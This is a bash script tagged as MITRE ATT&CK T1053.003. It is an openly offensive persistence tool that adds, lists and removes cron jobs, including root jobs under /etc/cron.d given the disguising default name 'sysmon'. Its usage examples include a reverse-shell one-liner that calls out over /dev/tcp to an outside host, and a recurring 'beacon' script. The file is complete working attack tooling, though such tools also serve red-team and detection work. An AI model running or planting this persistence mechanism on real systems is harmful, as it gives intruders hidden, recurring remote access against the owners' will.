#!/usr/bin/env bash
# ATT&CK: T1053.003 - Scheduled Task/Job: Cron
set -euo pipefail

GREEN='\e[32m'; YELLOW='\e[33m'; RED='\e[31m'; RESET='\e[0m'

usage() {
    cat >&2 <<EOF
Usage: $(basename "$0") <mode> [options]

Modes:
  add     Add a cron entry for persistence
  list    Show cron entries for all accessible users
  remove  Remove a cron entry by matching command string

Options for 'add':
  -c <command>    Command to execute
  -i <interval>   Cron expression (default: "* * * * *" — every minute)
  -s              Write to /etc/cron.d/ instead of user crontab (requires root)
  -n <name>       Job name for /etc/cron.d/ file (default: sysmon)

Options for 'remove':
  -c <command>    Command string to remove from crontab

Examples:
  $(basename "$0") add -c "bash -i >& /dev/tcp/10.10.10.10/4444 0>&1"
  $(basename "$0") add -i "0 * * * *" -c "/tmp/beacon.sh"
  $(basename "$0") add -s -n updater -c "/opt/updater.sh" -i "*/5 * * * *"
  $(basename "$0") list
  $(basename "$0") remove -c "/tmp/beacon.sh"
EOF
    exit 1
}

[[ $# -lt 1 ]] && usage
MODE=$1
shift

COMMAND=""
INTERVAL="* * * * *"
SYSTEM=false
JOB_NAME="sysmon"

while getopts ":c:i:sn:h" opt; do
    case $opt in
        c) COMMAND=$OPTARG ;;
        i) INTERVAL=$OPTARG ;;
        s) SYSTEM=true ;;
        n) JOB_NAME=$OPTARG ;;
        h) usage ;;
        :) echo -e "${RED}[-] Option -$OPTARG requires an argument${RESET}" >&2; usage ;;
        \?) echo -e "${RED}[-] Unknown option: -$OPTARG${RESET}" >&2; usage ;;
    esac
done

add_cron() {
    [[ -z "$COMMAND" ]] && { echo -e "${RED}[-] -c <command> required${RESET}" >&2; usage; }

    if [[ "$SYSTEM" == true ]]; then
        [[ $EUID -eq 0 ]] || { echo -e "${RED}[-] Root required for system cron${RESET}" >&2; exit 2; }
        local cron_file="/etc/cron.d/$JOB_NAME"
        echo "$INTERVAL root $COMMAND" > "$cron_file"
        chmod 644 "$cron_file"
        echo -e "${GREEN}[+] System cron written: $cron_file${RESET}"
        echo -e "${GREEN}    $INTERVAL root $COMMAND${RESET}"
    else
        (crontab -l 2>/dev/null || true; echo "$INTERVAL $COMMAND") | crontab -
        echo -e "${GREEN}[+] User cron added for $(whoami)${RESET}"
        echo -e "${GREEN}    $INTERVAL $COMMAND${RESET}"
    fi
}

list_crons() {
    echo -e "${YELLOW}[*] Current user crontab ($(whoami)):${RESET}"
    crontab -l 2>/dev/null || echo "    (empty)"

    if [[ $EUID -eq 0 ]]; then
        echo -e "\n${YELLOW}[*] /etc/cron.d/:${RESET}"
        ls /etc/cron.d/ 2>/dev/null | while read -r f; do
            echo -e "${GREEN}[+] /etc/cron.d/$f${RESET}"
            cat "/etc/cron.d/$f" | sed 's/^/    /'
        done

        echo -e "\n${YELLOW}[*] System crontabs (/var/spool/cron/crontabs/):${RESET}"
        ls /var/spool/cron/crontabs/ 2>/dev/null | while read -r u; do
            echo -e "${GREEN}[+] $u:${RESET}"
            cat "/var/spool/cron/crontabs/$u" 2>/dev/null | grep -v '^#' | grep -v '^$' | sed 's/^/    /'
        done
    fi
}

remove_cron() {
    [[ -z "$COMMAND" ]] && { echo -e "${RED}[-] -c <command> required${RESET}" >&2; usage; }
    local before after
    before=$(crontab -l 2>/dev/null | wc -l || true)
    { crontab -l 2>/dev/null || true; } | { grep -vF "$COMMAND" || true; } | crontab -
    after=$(crontab -l 2>/dev/null | wc -l || true)
    if [[ "$before" -gt "$after" ]]; then
        echo -e "${GREEN}[+] Removed cron entry matching: $COMMAND${RESET}"
    else
        echo -e "${YELLOW}[*] No matching entry found${RESET}"
    fi
}

case $MODE in
    add)    add_cron ;;
    list)   list_crons ;;
    remove) remove_cron ;;
    -h|--help) usage ;;
    *) echo -e "${RED}[-] Unknown mode: $MODE${RESET}" >&2; usage ;;
esac
